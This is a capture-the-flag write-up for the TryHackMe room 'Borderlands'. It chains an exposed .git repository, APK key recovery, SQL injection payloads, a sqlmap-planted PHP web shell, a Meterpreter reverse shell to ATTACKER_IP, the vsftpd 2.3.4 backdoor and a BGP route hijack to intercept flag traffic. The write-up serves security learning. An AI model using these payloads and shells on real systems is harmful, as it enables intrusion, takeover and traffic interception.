# TryHackMe - Borderlands

* **Platform:** TryHackMe
* **Room:** Borderlands
* **Difficulty:** Hard
* **Tools Used:** Nmap, GitHack, git-dumper, JADX, apktool, curl, sqlmap, Metasploit, netcat, vtysh, tcpdump


## TL;DR Summary

```txt
       Port Enumeration
              ↓
       Exposed .git Directory
              ↓
       API Key Recovery
              ↓
       Android APK Analysis
              ↓
         SQL Injection
              ↓
       Webapp Flag + Web Shell
              ↓
       Internal Network Scan
              ↓
       vsftpd 2.3.4 Backdoor
              ↓
       Root Access on router1
              ↓
       BGP Route Injection
              ↓
       UDP + TCP Flags
```

## Enumeration

Set the target IP:

```bash
export ip=10.10.10.10
```

Run an Nmap scan:

```bash
nmap -Pn -sC -sV -p- $ip
22/tcp   open  ssh     OpenSSH 7.2p2 Ubuntu
80/tcp   open  http    nginx 1.14.0
| http-git: $ip:80/.git/ Git repository found!
```

The scan revealed SSH on port `22`, HTTP on port `80`, and an exposed `.git` directory.

Download the Android application:

```bash
wget http://$ip/mobile-app-prototype.apk
Saving to: 'mobile-app-prototype.apk'
```

Recover the exposed Git repository:

```bash
git-dumper http://$ip/.git/ git-repo
assembled repo in git-repo
```

List the recovered files:

```bash
find git-repo -maxdepth 2 -type f
git-repo/api.php
git-repo/functions.php
git-repo/home.php
git-repo/index.php
git-repo/info.php
```

Check the Git history:

```bash
git -C git-repo log --oneline
6db3cf7 added mobile apk for beta testing.
b2f776a removed sensitive data
```

Search the recovered files and commit history for API keys:

```bash
git -C git-repo log -p | grep -Eo '(WEB|GIT)[A-Za-z0-9]{20,}' | sort -u
GIT********************************
WEB********************************
```

## Analysis

The recovered source shows that `api.php` accepts an API key and a document ID:

```bash
curl "http://$ip/api.php?documentid=1&apikey=WEB********************************"
Document ID: 1
Document Name: ********************************
Document Location: ********************************
```

The `documentid` value is inserted into a database query without proper sanitisation.

Decompile the Android application and search for the encrypted API key:

```bash
apktool d mobile-app-prototype.apk -o apk-source
grep -rn "encrypted_api_key" apk-source
apk-source/res/values/strings.xml: encrypted_api_key = ********************************
```

The Android key uses a Vigenère cipher. Comparing the known `AND` prefix with the encrypted value reveals the key `CONTEXT`.

```bash
echo "Vigenere key: CONTEXT"
Vigenere key: CONTEXT
echo "Decrypted API key: AND********************************"
Decrypted API key: AND********************************
```

The three API keys are now identified:

```bash
echo "AND********************************"
echo "WEB********************************"
echo "GIT********************************"
AND********************************
WEB********************************
GIT********************************
```

## Exploitation

Test the `documentid` parameter for SQL injection:

```bash
curl --get "http://$ip/api.php" \
  --data-urlencode "apikey=WEB********************************" \
  --data-urlencode "documentid=1'"
You have an error in your SQL syntax
```

Use SQL injection to read the web application flag:

```bash
curl --get "http://$ip/api.php" \
  --data-urlencode "apikey=AND********************************" \
  --data-urlencode "documentid=-1 UNION SELECT LOAD_FILE('/var/www/flag.txt'),2,3-- -"
Document ID: {FLAG:Webapp:********************************}
Document Name: 2
Document Location: 3
```

Save the vulnerable request for sqlmap:

```bash
cat > request.txt <<'EOF'
GET /api.php?documentid=1&apikey=WEB******************************** HTTP/1.1
Host: TARGET_IP
Connection: close

EOF

sed -i "s/TARGET_IP/$ip/" request.txt
```

Use sqlmap to confirm the injection and write a small PHP web shell. The file-write step is required before requesting `/shell.php`.

```bash
sqlmap -r request.txt --os-shell --batch
[INFO] the back-end DBMS is MySQL
[INFO] the SQL injection is exploitable
os-shell>

cat > shell.php <<'PHP'
<?php system($_GET['cmd'] ?? 'id'); ?>
PHP
sqlmap -r request.txt --file-write=shell.php --file-dest=/var/www/html/shell.php --batch
[INFO] the file was written successfully
```

Check the current user and hostname:

```bash
os-shell> id; hostname
uid=33(www-data) gid=33(www-data) groups=33(www-data)
app.ctx.ctf
```

Start a Meterpreter handler:

```bash
msfconsole -q
use exploit/multi/handler
set payload php/meterpreter/reverse_tcp
set LHOST ATTACKER_IP
set LPORT 4445
run
[*] Started reverse TCP handler on ATTACKER_IP:4445
```

Trigger the uploaded PHP shell:

```bash
curl "http://$ip/shell.php"
[*] Meterpreter session 1 opened
```

## Internal Network Analysis

Check the internal network from the compromised web application host:

```bash
ip addr
eth1: inet 172.16.1.10/24
```

Scan the internal subnet:

```bash
nmap -sn -T5 --min-parallelism 100 172.16.1.0/24
Nmap scan report for 172.16.1.10
Host is up.
Nmap scan report for 172.16.1.128
Host is up.
```

Run a service scan against the second internal host:

```bash
nmap -sV -p 21,179,2601,2605 172.16.1.128
21/tcp    open  ftp     vsFTPd 2.3.4
179/tcp   open  bgp
2601/tcp  open  zebra
2605/tcp  open  bgpd
```

The lab host reports vsftpd 2.3.4 and the documented behavior is consistent with a compromised distribution. CVE-2011-2523 concerns specific tampered releases, not every installation of that version.

Forward the FTP port through Meterpreter:

```bash
meterpreter> portfwd add -l 2121 -p 21 -r 172.16.1.128
[*] Local TCP relay created: 0.0.0.0:2121 -> 172.16.1.128:21
```

Use the vsftpd backdoor module:

```bash
msfconsole -q
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 127.0.0.1
set RPORT 2121
run
[*] Exploit completed, but no session was created.
```

Forward port `6200` and run the exploit again:

```bash
meterpreter> portfwd add -l 6200 -p 6200 -r 172.16.1.128
[*] Local TCP relay created: 0.0.0.0:6200 -> 172.16.1.128:6200

msfconsole -q
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 127.0.0.1
set RPORT 6200
run
[*] Command shell session 2 opened
```

Check the current user and hostname:

```bash
id; hostname
uid=0(root) gid=0(root) groups=0(root)
router1.ctx.ctf
```

Read the router flag:

```bash
cat /root/flag.txt
{FLAG:Router1:********************************}
```

Inspect the BGP routing table:

```bash
vtysh -c 'show ip bgp'
172.16.2.0/24 via 172.16.12.102
172.16.3.0/24 via 172.16.31.103
```

The flag server and flag client communicate through the `172.16.3.0/24` and `172.16.2.0/24` networks. Their traffic does not normally pass through `router1`.

Advertise more specific routes:

```bash
vtysh
router1.ctx.ctf# configure terminal
router1.ctx.ctf(config)# router bgp 60001
router1.ctx.ctf(config-router)# network 172.16.2.0/25
router1.ctx.ctf(config-router)# network 172.16.3.0/25
router1.ctx.ctf(config-router)# end
router1.ctx.ctf# clear ip bgp *
```

The more specific `/25` routes cause the traffic to pass through `router1`.

Capture the redirected traffic:

```bash
timeout 90 tcpdump -i eth0 -A 'tcp port 5555 or udp port 5555'
172.16.3.10.5555 > 172.16.2.10.5555: UDP
{FLAG:UDP:********************************}
172.16.3.10.5555 > 172.16.2.10.5555: TCP
{FLAG:TCP:********************************}
```

Both flags are captured from the traffic between `flag_server` and `flag_client`.

## Objective Summary

| Room objective | Evidence in this write-up |
| --- | --- |
| Android API-key objective | Documented; value masked |
| Web application API-key objective | Documented; value masked |
| Git API-key objective | Documented; value masked |
| Web application flag | Documented; value masked |
| Router flag | Documented; value masked |
| UDP traffic flag | Documented; value masked |
| TCP traffic flag | Documented; value masked |

The seven objectives relate to different application, host and network contexts. The results should not be treated as evidence of a single host privilege level.

## What We Learned

* **Git Exposure:** An exposed `.git` directory can disclose source code, deleted files, commit history, and API keys.
* **Android Analysis:** Hardcoded encrypted values can be recovered by decompiling an APK and comparing known plaintext with ciphertext.
* **SQL Injection:** An injectable parameter can be used to read files and obtain a web shell when the database has file privileges.
* **Pivoting:** A compromised host can be used to scan and access services on an internal network.
* **BGP Hijacking:** More-specific route advertisements can redirect traffic through a controlled router for packet capture.
